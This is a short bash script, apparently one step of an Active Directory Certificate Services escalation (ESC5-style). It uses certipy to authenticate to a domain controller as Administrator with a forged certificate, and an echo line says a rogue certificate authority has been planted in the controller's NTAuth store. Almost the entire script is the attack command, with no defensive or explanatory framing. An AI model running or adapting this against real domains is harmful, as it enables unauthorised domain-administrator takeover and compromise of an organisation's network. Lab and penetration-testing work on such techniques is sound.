#!/usr/bin/env bash
set -u
export PATH=$HOME/.local/bin:$PATH
cd /tmp/esc5a || exit 1
DC=10.0.0.10
ts() { date '+%H:%M:%S'; }
echo "[$(ts)] auth with the forged Administrator certificate (rogue CA now in the DC's enterprise NTAuth store)"
certipy auth -pfx administrator_forged.pfx -dc-ip $DC -ns $DC 2>&1 | tail -12
echo "[$(ts)] done"
